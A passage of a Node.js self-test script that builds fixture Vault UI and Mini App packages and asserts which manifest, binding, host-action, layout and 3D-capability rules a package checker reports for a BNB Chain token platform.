#!/usr/bin/env node
import assert from "node:assert/strict";
import { execFileSync } from "node:child_process";
import fs from "node:fs";
import path from "node:path";
import process from "node:process";
import {
  collectSourceHashes,
  E2E_DIST_DIR,
  E2E_REPORT_KIND,
  E2E_REPORT_TOOL,
  E2E_REPORT_VERSION,
  MANIFEST_SCHEMA_PATH,
  REQUIRED_PHASES,
  REQUIRED_VIEWPORTS,
  selectE2EBinding,
  sourceSha256FromFileHashes,
} from "./e2e-report-utils.mjs";
import { runVaultCheck, runVaultCheckWithTokenContracts } from "./vault-check.mjs";
import { supportedThreeR3FProfiles } from "./mini-app-capabilities.mjs";
import { HOST_ACTION_ID_PATTERN, MAX_HOST_ACTIONS } from "../src/sdk/hostActionPolicy.mjs";

const ROOT = process.cwd();
const FIXTURE_PREFIX = `check-selftest-${process.pid}-${Date.now()}`;
const FACTORY = "0xc3e4ee8f3c616d16297fafcb9daab122d31efa9e";
const PLACEHOLDER_FACTORY = "0x1000000000000000000000000000000000000001";
const PLACEHOLDER_TOKEN = "0x2000000000000000000000000000000000000002";
const NON_ERC20_TOKEN = "0x2000000000000000000000000000000000007777";
const STANDARD_MINI_APP_PREVIEW_TOKEN = "0x9adc2f9dbc4578808f0cdb30d51b5199ff4b8888";
const NON_7777_TOKEN = "0x55d398326f99059fF775485246999027B3197955";
const ZERO_ADDRESS = "0x0000000000000000000000000000000000000000";
const TOKEN = "0x286184b2660a2822671a33f24c4517f593947777";
const SECOND_TOKEN = "0x6BcC641D1eF33c4d7A2C9536a3E0356F77Ff7777";
const TOKEN_8888 = "0x3000000000000000000000000000000000008888";
const VAULT = "0x3000000000000000000000000000000000000003";
const EXTERNAL_CONTRACT = "0x4000000000000000000000000000000000000004";
const FIXTURE_ULID = "01K9V9Z0P0AAAAAAAAAAAAAAAA";
const TRADINGVIEW_FRAME_SRC = "https://s.tradingview.com/widgetembed/?symbol=NASDAQ%3ANVDA&interval=60&theme=dark&style=1";
const DEXSCREENER_FRAME_SRC = "https://dexscreener.com/bsc/0x1111111111111111111111111111111111111111?embed=1&theme=dark";
const INDEX_PATH = path.join(ROOT, "src", "vaults", "index.ts");
const originalIndex = fs.readFileSync(INDEX_PATH, "utf8");

const createdFolderNames = [];
const createdPackagePaths = [];
const passed = [];

function baseManifest(overrides = {}) {
  return {
    name: "Selftest Vault UI",
    match: {
      bindings: [{ chainId: 56, factoryAddress: FACTORY, tokenAddresses: [TOKEN] }],
    },
    i18n: ["en"],
    ...overrides,
  };
}

function artifactIdForFolderName(folderName) {
  return `vaultui_${folderName}_${FIXTURE_ULID}`;
}

function writeVault(folderName, { manifest = baseManifest(), component, abi = "export const vaultAbi = [] as const;\n", i18n } = {}) {
  const vaultDir = path.join(ROOT, "src", "vaults", folderName);
  fs.mkdirSync(vaultDir, { recursive: true });
  createdFolderNames.push(folderName);
  const nextManifest = {
    artifactId: artifactIdForFolderName(folderName),
    ...manifest,
  };
  fs.writeFileSync(
    path.join(vaultDir, "Component.tsx"),
    component ||
      `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { useFlapSdk } from "@/src/sdk";

export default function SelftestVault(_props: VaultComponentProps) {
  const { i18n } = useFlapSdk();
  return <div>{i18n.t("title")}</div>;
}
`,
  );
  fs.writeFileSync(path.join(vaultDir, "manifest.json"), `${JSON.stringify(nextManifest, null, 2)}\n`);
  fs.writeFileSync(path.join(vaultDir, "VaultABI.ts"), abi);
  fs.writeFileSync(path.join(vaultDir, "i18n.json"), `${JSON.stringify(i18n || { en: { title: "Selftest" } }, null, 2)}\n`);
}

function writeLaunchConfig(folderName, content) {
  fs.writeFileSync(
    path.join(ROOT, "src", "vaults", folderName, "LaunchConfig.tsx"),
    content || `"use client";

import type { VaultLaunchConfigComponentProps } from "@/src/sdk";

export default function LaunchConfig({ messages, onChange }: VaultLaunchConfigComponentProps) {
  return (
    <button type="button" onClick={() => onChange({ status: "valid", values: {} })}>
      {messages["launch.ready"]}
    </button>
  );
}
`,
  );
}

function componentWithRiskBody(body) {
  return `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { readTaxVaultHostContext, useFlapSdk } from "@/src/sdk";
import { Alert, StatusBadge } from "@/src/ui";

export default function SelftestVault(_props: VaultComponentProps) {
  const { context, i18n } = useFlapSdk();
  const host = readTaxVaultHostContext(context.host);
  const riskLevel =
    host.vaultInfo?.riskLevel ??
    host.taxInfo?.vaultInfo?.riskLevel ??
    null;
  const riskLabel = riskLevel == null ? i18n.t("risk.missing") : String(riskLevel);
${body}
}
`;
}

function writePassingE2EReport(folderName, { chainId = 56, tokenAddress = TOKEN, factoryAddress = FACTORY, vaultAddress } = {}) {
  const manifest = JSON.parse(fs.readFileSync(path.join(ROOT, "src", "vaults", folderName, "manifest.json"), "utf8"));
  const fileSha256 = collectSourceHashes(ROOT, folderName);
  const sourceSha256 = sourceSha256FromFileHashes(fileSha256);
  const checks = REQUIRED_VIEWPORTS.flatMap((viewport) => [
    ...REQUIRED_PHASES.map((phase) => ({
      id: `${viewport}-${phase}`,
      viewport,
      phase,
      wrongNetwork: false,
      passed: true,
      issues: [],
    })),
    {
      id: `${viewport}-wrong-network`,
      viewport,
      phase: "internal-market",
      wrongNetwork: true,
      passed: true,
      issues: [],
    },
  ]);
  const report = {
    kind: E2E_REPORT_KIND,
    schemaVersion: E2E_REPORT_VERSION,
    generatedBy: E2E_REPORT_TOOL,
    generatedAt: new Date().toISOString(),
    folderName,
    artifactId: manifest.artifactId,
    sourcePackage: `src/vaults/${folderName}`,
    sourceSha256,
    fileSha256,
    previewSource: {
      verified: true,
      componentSha256: fileSha256[`src/vaults/${folderName}/Component.tsx`],
      endpoint: "/api/runtime/e2e-source",
    },
    manifestSha256: fileSha256[`src/vaults/${folderName}/manifest.json`],
    schemaSha256: fileSha256[MANIFEST_SCHEMA_PATH],
    binding: {
      chainId,
      tokenAddress,
      ...(vaultAddress ? { vaultAddress } : {}),
      ...(factoryAddress ? { factoryAddress } : {}),
      tokenPolicy:
        chainId === 97
          ? "testnet"
          : chainId === 4663
            ? "robinhood-mainnet"
            : chainId === 46630
              ? "robinhood-testnet"
              : "mainnet-fallback",
    },
    viewports: [
      { id: "pc", width: 1440, height: 900 },
      { id: "ipad", width: 834, height: 1194 },
      { id: "h5", width: 390, height: 844 },
    ],
    phases: REQUIRED_PHASES,
    passed: true,
    summary: { blocking: 0, warning: 0, info: checks.length },
    layoutCheckSummary: {
      horizontalOverflow: 0,
      scopeOutOfViewport: 0,
      textOverflow: 0,
      controlCovered: 0,
      controlOverlap: 0,
      riskStatus: 0,
      wrongNetworkState: 0,
      renderErrors: 0,
    },
    checks,
  };
  const reportDir = path.join(ROOT, E2E_DIST_DIR, folderName);
  fs.mkdirSync(reportDir, { recursive: true });
  fs.writeFileSync(path.join(reportDir, "qa-report.json"), `${JSON.stringify(report, null, 2)}\n`);
}

function assertRule(label, result, ruleId, severity) {
  const found = result.issues.find((item) => item.ruleId === ruleId && (!severity || item.severity === severity));
  assert.ok(found, `${label}: expected ${severity || "any"} ${ruleId}`);
  passed.push(label);
}

function assertNoRule(label, result, ruleId, severity) {
  const found = result.issues.find((item) => item.ruleId === ruleId && (!severity || item.severity === severity));
  assert.equal(found, undefined, `${label}: did not expect ${severity || "any"} ${ruleId}`);
  passed.push(label);
}

try {
  const supportedThreeProfiles = supportedThreeR3FProfiles(ROOT);
  assert.equal(supportedThreeProfiles[0].dependencies["@react-three/fiber"], "9.7.0");
  assert.equal(
    supportedThreeProfiles.some(
      (profile) => profile.dependencies["@react-three/fiber"] === "8.18.0",
    ),
    true,
  );
  passed.push("three-r3f-v1 keeps current React 19 and accepted legacy React 18 dependency revisions");

  const invalidFolderResult = runVaultCheck("../bad", { silent: true });
  assertRule("invalid folder name is reported as JSON-compatible result", invalidFolderResult, "cli/invalid-folder-name", "blocking");
  assert.equal(invalidFolderResult.ok, false);
  assert.equal(invalidFolderResult.code, "cli/invalid-folder-name");
  assert.equal(invalidFolderResult.error, invalidFolderResult.issues[0].message);
  assert.equal(invalidFolderResult.fixHint, invalidFolderResult.issues[0].fixHint);
  assert.ok(invalidFolderResult.agent.nextActions[0].fixHint);
  passed.push("blocking check output exposes code, error, fixHint, and agent.nextActions");

  const artifactIdSlug = `${FIXTURE_PREFIX}-artifact-id`;
  writeVault(artifactIdSlug, {
    manifest: baseManifest({ artifactId: "vaultui_other-slug_01K9V9Z0P0BBBBBBBBBBBBBBBB" }),
  });
  assertRule("artifactId folder-name segment must match package folder", runVaultCheck(artifactIdSlug, { silent: true }), "manifest-schema/artifact-id-folder-name-mismatch", "blocking");

  const duplicateOneSlug = `${FIXTURE_PREFIX}-dup-one`;
  const duplicateTwoSlug = `${FIXTURE_PREFIX}-dup-two`;
  const duplicateArtifactId = `vaultui_${duplicateTwoSlug}_${FIXTURE_ULID}`;
  writeVault(duplicateOneSlug, {
    manifest: baseManifest({ artifactId: duplicateArtifactId }),
  });
  writeVault(duplicateTwoSlug, {
    manifest: baseManifest({ artifactId: duplicateArtifactId }),
  });
  assertRule("artifactId must be unique across Vault packages", runVaultCheck(duplicateTwoSlug, { silent: true }), "manifest-schema/duplicate-artifact-id", "blocking");

  const tokenPolicySlug = `${FIXTURE_PREFIX}-token-policy`;
  writeVault(tokenPolicySlug, {
    manifest: baseManifest({
      match: {
        bindings: [{ chainId: 56, factoryAddress: FACTORY, tokenAddresses: [TOKEN] }],
      },
    }),
  });
  const tokenPolicyCheck = runVaultCheck(tokenPolicySlug, { silent: true });
  assert.equal(tokenPolicyCheck.issues.some((item) => item.ruleId === "manifest-binding/ca-policy-not-in-manifest"), false);
  assert.equal(tokenPolicyCheck.issues.some((item) => item.ruleId === "manifest-binding/invalid-token-address-list"), false);
  assert.equal(tokenPolicyCheck.issues.some((item) => item.ruleId === "manifest-binding/missing-test-token"), false);
  passed.push("binding-level tokenAddresses reference lists are allowed");

  const hostActionSchema = JSON.parse(fs.readFileSync(path.join(ROOT, MANIFEST_SCHEMA_PATH), "utf8")).properties.hostActions;
  assert.equal(hostActionSchema.items.pattern, HOST_ACTION_ID_PATTERN);
  assert.equal(hostActionSchema.maxItems, MAX_HOST_ACTIONS);
  assert.equal(hostActionSchema.uniqueItems, true);

  const hostActionComponent = componentWithRiskBody(`  const sdk = useFlapSdk();
  const phase = context.host?.marketPhase;
  return <><StatusBadge>{riskLabel}</StatusBadge><button type="button" disabled={!phase} onClick={() => void sdk.executeHostAction?.("rewards.claim")}>{i18n.t("title")}</button></>;`);
  const hostActionSlug = `${FIXTURE_PREFIX}-host-action`;
  writeVault(hostActionSlug, {
    manifest: baseManifest({ hostActions: ["rewards.claim"] }),
    component: hostActionComponent,
  });
  const hostActionCheck = runVaultCheck(hostActionSlug, { silent: true });
  assertRule("host action declaration carries a review requirement", hostActionCheck, "manual-review/host-actions", "warning");
  assertNoRule("declared host action satisfies source check", hostActionCheck, "security/undeclared-host-action", "blocking");
  assert.deepEqual(hostActionCheck.review.hostActions[0].actionIds, ["rewards.claim"]);

  const undeclaredActionSlug = `${FIXTURE_PREFIX}-undeclared-action`;
  writeVault(undeclaredActionSlug, { component: hostActionComponent });
  assertRule("using a host action requires a declaration", runVaultCheck(undeclaredActionSlug, { silent: true }), "security/undeclared-host-action", "blocking");

  const mismatchedActionSlug = `${FIXTURE_PREFIX}-mismatched-action`;
  writeVault(mismatchedActionSlug, { manifest: baseManifest({ hostActions: ["membership.claim"] }), component: hostActionComponent });
  assertRule("the same action name in a different namespace does not authorize a call", runVaultCheck(mismatchedActionSlug, { silent: true }), "security/undeclared-host-action", "blocking");

  const membershipSlug = `${FIXTURE_PREFIX}-membership-action`;
  writeVault(membershipSlug, {
    manifest: baseManifest({ hostActions: ["membership.renew"] }),
    component: hostActionComponent.replace('executeHostAction?.("rewards.claim")', 'executeHostAction?.("membership.renew")'),
  });
  const membershipCheck = runVaultCheck(membershipSlug, { silent: true });
  assertNoRule("a second namespace can declare an unrelated host action", membershipCheck, "manifest-schema/invalid-host-actions", "blocking");
  assertNoRule("a declared action in a second namespace satisfies source check", membershipCheck, "security/undeclared-host-action", "blocking");
  assert.deepEqual(membershipCheck.review.hostActions[0].actionIds, ["membership.renew"]);

  const actionPayloadSlug = `${FIXTURE_PREFIX}-host-action-payload`;
  writeVault(actionPayloadSlug, {
    manifest: baseManifest({ hostActions: ["rewards.claim"] }),
    component: hostActionComponent.replace('executeHostAction?.("rewards.claim")', 'executeHostAction?.("rewards.claim", { amount: 1 })'),
  });
  assertRule("host actions accept an ID only", runVaultCheck(actionPayloadSlug, { silent: true }), "security/undeclared-host-action", "blocking");

  const rawProofSlug = `${FIXTURE_PREFIX}-raw-proof`;
  writeVault(rawProofSlug, {
    manifest: baseManifest({ hostActions: ["rewards.claim"] }),
    component: hostActionComponent.replace("sdk.executeHostAction", 'sdk["requestLocalVaultProof"]'),
  });
  assertRule("project components cannot call the retired raw proof interface", runVaultCheck(rawProofSlug, { silent: true }), "security/raw-vault-proof-unavailable", "blocking");

  const invalidActionSlug = `${FIXTURE_PREFIX}-invalid-action`;
  writeVault(invalidActionSlug, { manifest: baseManifest({ hostActions: ["rewards.claim", "rewards.claim"] }) });
  assertRule("duplicate host action IDs are blocked", runVaultCheck(invalidActionSlug, { silent: true }), "manifest-schema/invalid-host-actions", "blocking");

  const wildcardActionSlug = `${FIXTURE_PREFIX}-wildcard-action`;
  writeVault(wildcardActionSlug, { manifest: baseManifest({ hostActions: ["rewards.*"] }) });
  assertRule("host action wildcards are blocked", runVaultCheck(wildcardActionSlug, { silent: true }), "manifest-schema/invalid-host-actions", "blocking");

  const miniAppHostActionSlug = `${FIXTURE_PREFIX}-mini-app-host-action`;
  writeVault(miniAppHostActionSlug, {
    manifest: baseManifest({ mode: "mini-app", hostActions: ["rewards.claim"], match: { bindings: [{ chainId: 56, tokenAddresses: [TOKEN] }] } }),
  });
  assertRule("ordinary Vault host actions are unavailable to Mini Apps", runVaultCheck(miniAppHostActionSlug, { silent: true }), "manifest-schema/invalid-host-actions", "blocking");

  const invalidSyntaxSlug = `${FIXTURE_PREFIX}-invalid-syntax`;
  writeVault(invalidSyntaxSlug, {
    component: componentWithRiskBody(`  return (
    <div>
      <StatusBadge>{riskLabel}}</StatusBadge>
    </div>
  );`),
    i18n: { en: { "risk.missing": "Risk status missing" } },
  });
  assertRule(
    "invalid TSX syntax is blocked before E2E or packaging",
    runVaultCheck(invalidSyntaxSlug, { silent: true }),
    "source-syntax/invalid-typescript",
    "blocking",
  );

  const standardLayoutSlug = `${FIXTURE_PREFIX}-standard-layout`;
  writeVault(standardLayoutSlug);
  const standardLayoutCheck = runVaultCheck(standardLayoutSlug, { silent: true });
  assertNoRule("omitted manifest layout keeps the standard layout without fullscreen review", standardLayoutCheck, "manual-review/fullscreen-layout", "warning");
  assert.equal(standardLayoutCheck.review.fullscreenLayouts.length, 0);
  passed.push("omitted manifest layout produces no fullscreen review output");

  const fullscreenLayoutSlug = `${FIXTURE_PREFIX}-fullscreen-layout`;
  writeVault(fullscreenLayoutSlug, {
    manifest: baseManifest({ layout: "fullscreen" }),
  });
  const fullscreenLayoutCheck = runVaultCheck(fullscreenLayoutSlug, { silent: true });
  assertRule("manifest layout fullscreen triggers manual review", fullscreenLayoutCheck, "manual-review/fullscreen-layout", "warning");
  assert.deepEqual(fullscreenLayoutCheck.review.fullscreenLayouts, [
    {
      layout: "fullscreen",
      field: "layout",
      severity: "warning",
      ruleId: "manual-review/fullscreen-layout",
    },
  ]);
  passed.push("fullscreen layout review output is machine-readable");

  for (const invalidLayout of ["fullwidth", "fullwide", "immersive"]) {
    const invalidLayoutSlug = `${FIXTURE_PREFIX}-${invalidLayout}`;
    writeVault(invalidLayoutSlug, {
      manifest: baseManifest({ layout: invalidLayout }),
    });
    assertRule(`manifest layout ${invalidLayout} is blocked`, runVaultCheck(invalidLayoutSlug, { silent: true }), "manifest-schema/invalid-layout", "blocking");
  }

  const invalidModeSlug = `${FIXTURE_PREFIX}-invalid-mode`;
  writeVault(invalidModeSlug, {
    component: componentWithRiskBody(`  return (
    <div>
      <StatusBadge>{riskLabel}</StatusBadge>
      {riskLevel === null ? <Alert>{i18n.t("risk.missing")}</Alert> : null}
    </div>
  );`),
    i18n: { en: { "risk.missing": "Risk status missing" } },
    manifest: baseManifest({ mode: "vault-ui" }),
  });
  assertRule("manifest mode values other than mini-app are blocked", runVaultCheck(invalidModeSlug, { silent: true }), "manifest-schema/invalid-mode", "blocking");

  const launchConfigMissingComponentSlug = `${FIXTURE_PREFIX}-launch-config-missing`;
  writeVault(launchConfigMissingComponentSlug, {
    manifest: baseManifest({ surfaces: ["vault-ui", "launch-config"] }),
  });
  assertRule(
    "launch-config surface requires LaunchConfig.tsx",
    runVaultCheck(launchConfigMissingComponentSlug, { silent: true }),
    "launch-config/missing-component",
    "blocking",
  );

  const launchConfigMissingExportSlug = `${FIXTURE_PREFIX}-launch-config-export`;
  writeVault(launchConfigMissingExportSlug, {
    manifest: baseManifest({ surfaces: ["vault-ui", "launch-config"] }),
  });
  writeLaunchConfig(launchConfigMissingExportSlug);
  assertRule(
    "launch-config surface requires the named bundle export",
    runVaultCheck(launchConfigMissingExportSlug, { silent: true }),
    "launch-config/missing-export",
    "blocking",
  );

  const launchConfigWriteSlug = `${FIXTURE_PREFIX}-launch-config-write`;
  writeVault(launchConfigWriteSlug, {
    component: `${componentWithRiskBody(`  return (
    <div>
      <StatusBadge>{riskLabel}</StatusBadge>
      {riskLevel === null ? <Alert>{i18n.t("risk.missing")}</Alert> : null}
    </div>
  );`)}
export { default as LaunchConfig } from "./LaunchConfig";
`,
    manifest: baseManifest({ surfaces: ["vault-ui", "launch-config"] }),
    i18n: { en: { "risk.missing": "Risk status missing", "launch.ready": "Ready" } },
  });
  writeLaunchConfig(
    launchConfigWriteSlug,
    `"use client";
import type { VaultLaunchConfigComponentProps } from "@/src/sdk";
import { TxButton } from "@/src/ui";
export default function LaunchConfig(_props: VaultLaunchConfigComponentProps) {
  return <TxButton state="idle" onClick={() => undefined}>Unsafe</TxButton>;
}
`,
  );
  assertRule(
    "launch-config components cannot send or simulate transactions",
    runVaultCheck(launchConfigWriteSlug, { silent: true }),
    "launch-config/write-capability",
    "blocking",
  );

  const launchConfigValidSlug = `${FIXTURE_PREFIX}-launch-config-valid`;
  writeVault(launchConfigValidSlug, {
    component: `${componentWithRiskBody(`  return (
    <div>
      <StatusBadge>{riskLabel}</StatusBadge>
      {riskLevel === null ? <Alert>{i18n.t("risk.missing")}</Alert> : null}
    </div>
  );`)}
export { default as LaunchConfig } from "./LaunchConfig";
`,
    manifest: baseManifest({ surfaces: ["vault-ui", "launch-config"] }),
    i18n: { en: { "risk.missing": "Risk status missing", "launch.ready": "Ready" } },
  });
  writeLaunchConfig(launchConfigValidSlug);
  const launchConfigValidResult = runVaultCheck(launchConfigValidSlug, { silent: true });
  assert.equal(
    launchConfigValidResult.issues.filter(
      (item) => item.severity === "blocking" && item.ruleId !== "preview-registration/missing-vault-module",
    ).length,
    0,
  );
  passed.push("declared launch-config components pass the controlled component boundary");

  const invalidMiniAppBindingSlug = `${FIXTURE_PREFIX}-invalid-mini-app-binding`;
  writeVault(invalidMiniAppBindingSlug, {
    component: componentWithRiskBody(`  return (
    <div>
      <StatusBadge>{riskLabel}</StatusBadge>
      {riskLevel === null ? <Alert>{i18n.t("risk.missing")}</Alert> : null}
    </div>
  );`),
    i18n: { en: { "risk.missing": "Risk status missing" } },
    manifest: baseManifest({ mode: "mini-app" }),
  });
  const invalidMiniAppBindingResult = runVaultCheck(invalidMiniAppBindingSlug, { silent: true });
  assertRule("mini-app mode rejects factory-scoped bindings", invalidMiniAppBindingResult, "manifest-binding/invalid-mini-app-binding", "blocking");

  const taxTokenMiniAppSlug = `${FIXTURE_PREFIX}-tax-token-mini-app`;
  writeVault(taxTokenMiniAppSlug, {
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { useFlapSdk } from "@/src/sdk";

export default function SelftestVault(_props: VaultComponentProps) {
  const { i18n } = useFlapSdk();
  return <div className="min-h-screen">{i18n.t("title")}</div>;
}
`,
    manifest: baseManifest({
      mode: "mini-app",
      displayTitle: { zh: "税币 Mini App", en: "Tax Token Mini App" },
      match: { bindings: [{ chainId: 56, tokenAddresses: [TOKEN] }] },
    }),
  });
  const taxTokenMiniAppResult = runVaultCheck(taxTokenMiniAppSlug, { silent: true });
  assertNoRule("mini-app mode accepts token-scoped 7777 Tax Token bindings", taxTokenMiniAppResult, "manifest-binding/invalid-mini-app-token", "blocking");
  assertNoRule("pure 7777 Mini App bindings are not treated as mixed", taxTokenMiniAppResult, "manifest-binding/mixed-mini-app-token-suffixes", "blocking");

  const mixedMiniAppSlug = `${FIXTURE_PREFIX}-mixed-mini-app`;
  writeVault(mixedMiniAppSlug, {
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { useFlapSdk } from "@/src/sdk";

export default function SelftestVault(_props: VaultComponentProps) {
  const { i18n } = useFlapSdk();
  return <div className="min-h-screen">{i18n.t("title")}</div>;
}
`,
    manifest: baseManifest({
      mode: "mini-app",
      displayTitle: { zh: "混合 Mini App", en: "Mixed Mini App" },
      match: { bindings: [{ chainId: 56, tokenAddresses: [TOKEN, TOKEN_8888] }] },
    }),
  });
  assertRule("mini-app mode rejects mixed 7777 and 8888 bindings", runVaultCheck(mixedMiniAppSlug, { silent: true }), "manifest-binding/mixed-mini-app-token-suffixes", "blocking");

  const miniAppMissingDisplayTitleSlug = `${FIXTURE_PREFIX}-mini-app-title`;
  writeVault(miniAppMissingDisplayTitleSlug, {
    manifest: baseManifest({
      mode: "mini-app",
      match: {
        bindings: [{ chainId: 56, tokenAddresses: [TOKEN_8888] }],
      },
    }),
  });
  assertRule("mini-app mode requires bilingual displayTitle", runVaultCheck(miniAppMissingDisplayTitleSlug, { silent: true }), "manifest-schema/mini-app-display-title-requires-bilingual", "blocking");

  const miniAppStringDisplayTitleSlug = `${FIXTURE_PREFIX}-mini-app-string-title`;
  writeVault(miniAppStringDisplayTitleSlug, {
    manifest: baseManifest({
      mode: "mini-app",
      displayTitle: "自测 Mini App / Selftest Mini App",
      match: {
        bindings: [{ chainId: 56, tokenAddresses: [TOKEN_8888] }],
      },
    }),
  });
  assertRule("mini-app mode rejects unstructured displayTitle", runVaultCheck(miniAppStringDisplayTitleSlug, { silent: true }), "manifest-schema/mini-app-display-title-requires-bilingual", "blocking");

  const miniAppMissingHeightSlug = `${FIXTURE_PREFIX}-mini-app-missing-height`;
  writeVault(miniAppMissingHeightSlug, {
    manifest: baseManifest({
      mode: "mini-app",
      displayTitle: { zh: "自测 Mini App", en: "Selftest Mini App" },
      match: {
        bindings: [{ chainId: 56, tokenAddresses: [TOKEN_8888] }],
      },
    }),
  });
  assertRule("mini-app mode requires a full-height root layout", runVaultCheck(miniAppMissingHeightSlug, { silent: true }), "mini-app-layout/missing-full-height-root", "blocking");

  const defaultAudioAssetSlug = `${FIXTURE_PREFIX}-default-audio-asset`;
  writeVault(defaultAudioAssetSlug);
  fs.writeFileSync(path.join(ROOT, "src", "vaults", defaultAudioAssetSlug, "bgm.mp3"), "audio");
  assertRule("default Vault UI audio assets require review", runVaultCheck(defaultAudioAssetSlug, { silent: true }), "manual-review/mini-app-audio-asset", "warning");
  assertNoRule("default Vault UI accepts top-level audio files", runVaultCheck(defaultAudioAssetSlug, { silent: true }), "package-structure/disallowed-vault-file", "blocking");

  const miniAppAudioAssetSlug = `${FIXTURE_PREFIX}-mini-app-audio-asset`;
  writeVault(miniAppAudioAssetSlug, {
    component: `"use client";

import type { VaultComponentProps } from "@/src/sdk";
import { useFlapSdk } from "@/src/sdk";
import bgmUrl from "./bgm.mp3";

export default function SelftestVault(_props: VaultComponentProps) {
  const { i18n } = useFlapSdk();
  return (
    <div className="min-h-screen">
      <audio src={bgmUrl} controls loop />
      <div>{i18n.t("title")}</div>
    </div>
  );
}
`,
    manifest: baseManifest({
      mode: "mini-app",
      displayTitle: { zh: "自测 Mini App", en: "Selftest Mini App" },
      match: {
        bindings: [{ chainId: 56, tokenAddresses: [TOKEN_8888] }],
      },
    }),
  });
  fs.writeFileSync(path.join(ROOT, "src", "vaults", miniAppAudioAssetSlug, "bgm.mp3"), "audio");
  const miniAppAudioAssetCheck = runVaultCheck(miniAppAudioAssetSlug, { silent: true });
  assertNoRule("mini-app mode accepts static imports for top-level audio assets", miniAppAudioAssetCheck, "imports-and-dependencies/disallowed-relative-import", "blocking");
  assertRule("mini-app audio assets are surfaced for human review", miniAppAudioAssetCheck, "manual-review/mini-app-audio-asset", "warning");

  const defaultThreeSlug = `${FIXTURE_PREFIX}-default-three`;
  writeVault(defaultThreeSlug, { component: `import { Canvas } from "@react-three/fiber";\nexport default function SelftestVault(){ return <Canvas />; }\n` });
  assertRule("default Vault UI blocks Three imports", runVaultCheck(defaultThreeSlug, { silent: true }), "imports-and-dependencies/unreviewed-import", "blocking");

  const defaultThreeWithCapabilitySlug = `${FIXTURE_PREFIX}-default-three-cap`;
  writeVault(defaultThreeWithCapabilitySlug, {
    component: `import { Canvas } from "@react-three/fiber";
import { readTaxVaultHostContext, useFlapSdk } from "@/src/sdk";
import { Alert, StatusBadge } from "@/src/ui";
export default function SelftestVault(){
  const { context, i18n } = useFlapSdk();
  const host = readTaxVaultHostContext(context.host);
  const riskLevel = host.vaultInfo?.riskLevel ?? host.taxInfo?.vaultInfo?.riskLevel ?? null;
  const riskLabel = riskLevel === 1 ? i18n.t("risk.low") : i18n.t("risk.missing");
  const cores = navigator.hardwareConcurrency;
  return <div data-flap-3d-state="ready" data-flap-3d-renderer="webgl2"><StatusBadge>{riskLabel}</StatusBadge>{riskLevel === null ? <Alert>{i18n.t("risk.missing")}</Alert> : null}<Canvas data-cores={cores} /></div>;
}
`,
    manifest: baseManifest({ capabilities: ["three-r3f-v1"] }),
    i18n: { en: { "risk.low": "Low risk", "risk.missing": "Risk status missing" } },
  });
  const defaultThreeWithCapabilityCheck = runVaultCheck(defaultThreeWithCapabilitySlug, { silent: true });
  assertNoRule("7777 Vault UI capability allows Three imports", defaultThreeWithCapabilityCheck, "imports-and-dependencies/unreviewed-import", "blocking");
  assertNoRule("7777 Vault UI capability allows reviewed 3D browser APIs", defaultThreeWithCapabilityCheck, "forbidden-api/browser-global-escape", "blocking");
  assertNoRule("7777 Vault UI capability keeps host risk integration", defaultThreeWithCapabilityCheck, "risk-status/missing-host-risk-state", "blocking");
  assertRule("7777 Vault UI capability emits its own manual review", defaultThreeWithCapabilityCheck, "manual-review/vault-ui-3d", "warning");
  assert.equal(defaultThreeWithCapabilityCheck.review.vaultUI3D.length, 1);

  const mixedThreeTokenSlug = `${FIXTURE_PREFIX}-mixed-three-token`;
  writeVault(mixedThreeTokenSlug, {
    component: componentWithRiskBody(`  return <div data-flap-3d-state="ready" data-flap-3d-renderer="webgl2"><StatusBadge>{riskLabel}</StatusBadge>{riskLevel === null ? <Alert>{i18n.t("risk.missing")}</Alert> : null}</div>;`),
    manifest: baseManifest({ capabilities: ["three-r3f-v1"], match: { bindings: [{ chainId: 56, factoryAddress: FACTORY, tokenAddresses: [TOKEN, TOKEN_8888] }] } }),
    i18n: { en: { "risk.missing": "Risk status missing" } },
  });
  assertRule("7777 Vault UI 3D blocks mixed 7777 and 8888 proof tokens", runVaultCheck(mixedThreeTokenSlug, { silent: true }), "manifest-binding/invalid-vault-ui-3d-token", "blocking");

  const vaultThreeMissingRiskSlug = `${FIXTURE_PREFIX}-vault-three-missing-risk`;
  writeVault(vaultThreeMissingRiskSlug, {
    component: `import { Canvas } from "@react-three/fiber";\nexport default function SelftestVault(){ return <div data-flap-3d-state="ready" data-flap-3d-renderer="webgl2"><Canvas /></div>; }\n`,
    manifest: baseManifest({ capabilities: ["three-r3f-v1"] }),
  });
  assertRule("7777 Vault UI 3D still requires host risk status", runVaultCheck(vaultThreeMissingRiskSlug, { silent: true }), "risk-status/missing-host-risk-state", "blocking");

  const miniAppThreeWithoutCapabilitySlug = `${FIXTURE_PREFIX}-mini-three-no-cap`;
  writeVault(miniAppThreeWithoutCapabilitySlug, {
    component: `import { Canvas } from "@react-three/fiber";\nexport default function SelftestVault(){ return <div className="min-h-screen"><Canvas /></div>; }\n`,
    manifest: baseManifest({ mode: "mini-app", displayTitle: { zh: "三维自测", en: "3D Selftest" }, match: { bindings: [{ chainId: 56, tokenAddresses: [TOKEN_8888] }] } }),
  });
  assertRule("Mini App without capability blocks Three imports", runVaultCheck(miniAppThreeWithoutCapabilitySlug, { silent: true }), "imports-and-dependencies/unreviewed-import", "blocking");

  const miniAppThreeSlug = `${FIXTURE_PREFIX}-mini-three`;
  writeVault(miniAppThreeSlug, {
    component: `import { Canvas } from "@react-three/fiber";\nimport { Scene } from "./scene/Scene";\nexport default function SelftestVault(){ return <div className="min-h-screen" data-flap-3d-state="ready" data-flap-3d-renderer="webgl2"><Canvas><Scene /></Canvas></div>; }\n`,
    manifest: baseManifest({ mode: "mini-app", capabilities: ["three-r3f-v1"], displayTitle: { zh: "三维自测", en: "3D Selftest" }, match: { bindings: [{ chainId: 56, tokenAddresses: [TOKEN_8888] }] } }),
  });
  const threeVaultDir = path.join(ROOT, "src", "vaults", miniAppThreeSlug);
  fs.mkdirSync(path.join(threeVaultDir, "scene"), { recursive: true });
  fs.mkdirSync(path.join(threeVaultDir, "shaders"), { recursive: true });
  fs.mkdirSync(path.join(threeVaultDir, "assets"), { recursive: true });
